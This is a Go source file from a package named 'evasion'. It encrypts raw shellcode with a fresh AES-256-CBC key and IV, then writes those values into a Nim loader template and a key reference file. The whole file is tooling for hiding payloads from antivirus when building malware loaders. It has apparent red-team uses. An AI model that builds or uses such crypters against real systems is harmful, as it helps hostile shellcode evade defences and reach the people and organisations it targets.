// Package evasion implements local shellcode encryption and Nim loader builds.
package evasion

import (
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	_ "embed"
	"encoding/hex"
	"fmt"
	"io"
	"strings"
)

const (
	aesKeySize   = 32
	aesBlockSize = aes.BlockSize
)

// Encryption contains all files produced by one shellcode encryption build.
// Ciphertext is raw padded AES-CBC output; the IV is not prepended.
type Encryption struct {
	Key           []byte
	IV            []byte
	Ciphertext    []byte
	NimModule     string
	KeysReference string
}

//go:embed templates/crypto_keys.nim.tmpl
var cryptoKeysTemplate string

// EncryptCBCPadded applies PKCS#7 padding and AES-256-CBC encryption.
func EncryptCBCPadded(plaintext, key, iv []byte) ([]byte, error) {
	block, err := aesCipher(key, iv)
	if err != nil {
		return nil, err
	}
	padding := aesBlockSize - len(plaintext)%aesBlockSize
	padded := make([]byte, len(plaintext)+padding)
	copy(padded, plaintext)
	for i := len(plaintext); i < len(padded); i++ {
		padded[i] = byte(padding)
	}
	ciphertext := make([]byte, len(padded))
	cipher.NewCBCEncrypter(block, iv).CryptBlocks(ciphertext, padded)
	return ciphertext, nil
}

// DecryptCBCPadded decrypts raw AES-256-CBC ciphertext and validates PKCS#7 padding.
func DecryptCBCPadded(ciphertext, key, iv []byte) ([]byte, error) {
	block, err := aesCipher(key, iv)
	if err != nil {
		return nil, err
	}
	if len(ciphertext) == 0 || len(ciphertext)%aesBlockSize != 0 {
		return nil, fmt.Errorf("ciphertext length must be a nonzero multiple of %d", aesBlockSize)
	}
	plaintext := make([]byte, len(ciphertext))
	cipher.NewCBCDecrypter(block, iv).CryptBlocks(plaintext, ciphertext)
	padding := int(plaintext[len(plaintext)-1])
	if padding == 0 || padding > aesBlockSize || padding > len(plaintext) {
		return nil, fmt.Errorf("invalid PKCS#7 padding")
	}
	if !bytes.Equal(plaintext[len(plaintext)-padding:], bytes.Repeat([]byte{byte(padding)}, padding)) {
		return nil, fmt.Errorf("invalid PKCS#7 padding")
	}
	return plaintext[:len(plaintext)-padding], nil
}

func aesCipher(key, iv []byte) (cipher.Block, error) {
	if len(key) != aesKeySize {
		return nil, fmt.Errorf("AES-256 key must be %d bytes", aesKeySize)
	}
	if len(iv) != aesBlockSize {
		return nil, fmt.Errorf("CBC IV must be %d bytes", aesBlockSize)
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, fmt.Errorf("initialize AES-256: %w", err)
	}
	return block, nil
}

// EncryptShellcode generates fresh key material and matching Go/Nim artifacts.
func EncryptShellcode(shellcode []byte, random io.Reader) (Encryption, error) {
	if len(shellcode) == 0 {
		return Encryption{}, fmt.Errorf("shellcode is empty")
	}
	if random == nil {
		random = rand.Reader
	}
	key := make([]byte, aesKeySize)
	if _, err := io.ReadFull(random, key); err != nil {
		return Encryption{}, fmt.Errorf("generate AES-256 key: %w", err)
	}
	iv := make([]byte, aesBlockSize)
	if _, err := io.ReadFull(random, iv); err != nil {
		return Encryption{}, fmt.Errorf("generate CBC IV: %w", err)
	}
	ciphertext, err := EncryptCBCPadded(shellcode, key, iv)
	if err != nil {
		return Encryption{}, err
	}
	module := strings.ReplaceAll(cryptoKeysTemplate, "__KEY_BYTES__", nimBytes(key))
	module = strings.ReplaceAll(module, "__IV_BYTES__", nimBytes(iv))
	reference := fmt.Sprintf("Algorithm: AES-256-CBC\nPadding: PKCS#7\nPayload format: raw padded ciphertext (IV is not prepended)\nKey (hex): %s\nIV (hex): %s\n", hex.EncodeToString(key), hex.EncodeToString(iv))
	return Encryption{Key: key, IV: iv, Ciphertext: ciphertext, NimModule: module, KeysReference: reference}, nil
}

func nimBytes(data []byte) string {
	values := make([]string, len(data))
	for i, value := range data {
		values[i] = fmt.Sprintf("0x%02x'u8", value)
	}
	return strings.Join(values, ", ")
}
